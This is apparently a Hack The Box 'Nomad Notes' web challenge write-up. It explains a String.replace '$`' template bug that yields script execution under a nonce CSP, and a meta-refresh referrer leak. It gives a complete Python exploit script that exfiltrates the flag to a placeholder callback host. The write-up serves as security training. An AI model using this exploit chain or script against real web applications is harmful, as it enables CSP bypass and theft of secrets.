---
type: challenge
platform: Hack The Box
category: "web"
difficulty: "hard"
status: Documents
date_started: 2026-07-31
date_completed: 2026-07-31
tags:
  - htb
  - challenge
---

# Nomad Notes

## Overview

**Category:** web
**Difficulty:** hard
**Platform:** Hack The Box
**Date:** 2026-07-31

> [!note] Challenge Scenario
>
> > A digital-to-physical postcard service helping you bridge the gap between pixels and paper. From the neon lights of Tokyo to the romantic canals of Venice, some secrets are harder to seal than an envelope. Can you find the message hidden between the lines?
>
> The application renders user-controlled postcard fields and asks a Chromium bot to review a supplied path. The goal is to reach a privileged bot-only branch and recover the secret carried in a second bot's URL.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in this writeup.

## Vulnerability

### Template replacement bug

The custom renderer in `challenge/utils/utils.js` passes each template value directly as the replacement argument to JavaScript's `String.replace()`:

```javascript
function renderTemplate(template, data) {
  for (const key in data) {
    const value = data[key];
    const lines = template.split("\n").map((line) => {
      if (line.includes(`{{ ${key} }}`)) {
        return line.replace(`{{ ${key} }}`, value);
      }
      return line;
    });
    template = lines.join("\n");
  }
  return template;
}
```

This is not a literal substitution. In a replacement string, `$\`` expands to everything before the match. That behavior becomes exploitable on the postcard's nonce-authorized script line:

```html
<script nonce="{{" nonce }}>
  let secret = "{{ secret }}";
</script>
```

The controller HTML-escapes `secret` before rendering it:

```javascript
const data = {
  nonce: res.locals.nonce,
  date,
  recipient: escape(recipient),
  sender: escape(sender),
  message: escape(message),
  secret: escape(secret),
};
```

A direct quote therefore becomes `&quot;`. Script elements are raw-text elements, so the browser's HTML parser does not decode that entity into a JavaScript quote. Ordinary quote injection consequently fails.

However, a value beginning with `$\`;CODE//`causes`String.replace()` to copy the line prefix through the opening quote into the replacement. The resulting JavaScript has the effective structure:

```javascript
let secret = "<copied script prefix through opening quote>`;CODE//";
```

The copied quote was already present in the trusted template and was never passed through `escape()`. It closes the string, allowing `CODE` to execute inside the legitimate script element with the server-generated nonce. The random nonce is neither predicted nor stolen; its already-authorized script is transformed by replacement semantics. This is the key bug hinted at by “between the lines.”

### Why ordinary reflected XSS is insufficient

The response applies this CSP:

```javascript
res.setHeader(
  "Content-Security-Policy",
  `default-src 'none'; connect-src 'self'; script-src 'nonce-${nonce}'; ` +
    `style-src 'self'; img-src 'self'; frame-src 'none'; object-src 'none'; ` +
    `base-uri 'none'; form-action 'self'; frame-ancestors 'none'; ` +
    `require-trusted-types-for 'script';`,
);
```

Although `name` is rendered without escaping on `/destinations`, a newly injected `<script>` has no valid nonce, and event-handler JavaScript is also rejected. Thus ordinary destination-page reflected XSS does not execute. The useful script execution must first happen in the existing nonce-bearing postcard script.

### Reaching the privileged report branch

The report controller distinguishes normal submissions from bot-originated requests:

```javascript
if (
  isLoopback(req.socket.remoteAddress) &&
  isAllowedOrigin(headers.origin) &&
  headers["x-carta-auth-key"]
) {
  botVisit(
    `http://${HOST}:${PORT}/destinations?name=${encodeURIComponent(
      headers["x-carta-auth-key"],
    )}&flag=${encodeURIComponent(FLAG)}`,
  );
} else {
  botVisit(`http://${HOST}:${PORT}/${path}`);
}
```

Code running in the first bot performs a same-origin `fetch('/report', ...)`. Chromium connects from loopback, supplies the exact application `Origin`, and permits the custom `x-carta-auth-key` header under `connect-src 'self'`. This satisfies all three checks without URL parser confusion.

The header value then becomes the unescaped `name` on the second bot's destination page, while the secret is retained as the URL-encoded `flag` query parameter.

### Declarative exfiltration from the second bot

The destination template places `name` directly inside `<title>`:

```html
<title>{{ name }}'s Saved Destinations — Carta</title>
```

The header payload closes the title and inserts two meta elements:

```html
</title><meta name=referrer content=unsafe-url><meta http-equiv=refresh content="0;url=https://CALLBACK.EXAMPLE/">
```

No script is needed on this page. The policy does not contain `navigate-to`, so the meta refresh may navigate externally. The preceding `unsafe-url` referrer policy makes Chromium send the complete source URL as the `Referer`, including the encoded `flag` query parameter.

## Exploitation

1. Prepare an HTTPS request collector and substitute its URL for the callback placeholder.
2. Construct the destination HTML as JavaScript `\x3c` escapes. The first bot's JavaScript decodes these into literal `<` characters before placing the value in the request header.
3. Prefix the postcard `secret` with `$\`` so replacement expansion copies the trusted script prefix and opening quote.
4. Execute a same-origin `POST /report` with the destination HTML in `x-carta-auth-key`.
5. Submit the crafted postcard path to the public `/report` endpoint, causing the first bot to visit it.
6. Let the privileged branch launch the second bot with the secret in its destination URL.
7. Read the callback request's `Referer`, parse its query string, and URL-decode the `flag` parameter.

The complete exploit is:

```python
#!/usr/bin/env python3
"""Usage: python3 exploit.py TARGET_BASE HTTPS_CALLBACK"""

import sys
import urllib.parse
import urllib.request

def main() -> None:
    if len(sys.argv) != 3:
        raise SystemExit(f"usage: {sys.argv[0]} TARGET_BASE CALLBACK_URL")

    base = sys.argv[1].rstrip("/")
    callback = sys.argv[2]
    if "`" in callback or "${" in callback:
        raise SystemExit("callback must not contain a backtick or '${'")

    destination_html = (
        r"\x3c/title\x3e"
        r"\x3cmeta name=referrer content=unsafe-url\x3e"
        rf"\x3cmeta http-equiv=refresh content=\x220;url={callback}\x22\x3e"
    )


    secret = (
        "$`;fetch(`/report`,{method:`POST`,headers:{"
        "[`x-carta-auth-key`]:`" + destination_html + "`,"
        "[`content-type`]:`application/x-www-form-urlencoded`},"
        "body:`path=x`})//"
    )
    bot_path = "postcard?secret=" + urllib.parse.quote(secret, safe="")

    request = urllib.request.Request(
        base + "/report",
        data=urllib.parse.urlencode({"path": bot_path}).encode(),
        method="POST",
    )
    opener = urllib.request.build_opener(urllib.request.HTTPRedirectHandler())
    response = opener.open(request, timeout=15)
    print(f"trigger status={response.status} final_url={response.url}")
    print("Inspect the callback Referer and URL-decode its flag parameter.")


if __name__ == "__main__":
    main()
```

Run it as follows:

```bash
python3 exploit.py http://TARGET:PORT https://CALLBACK.EXAMPLE/
```

The callback receives a request whose `Referer` points to `/destinations`, with `name` and `flag` in its query string. URL-decoding that `flag` value produces the submitted solution.

> [!info] Tools Used
>
> - `python3`
> - `chromium`

## Flag

`HTB{...}`
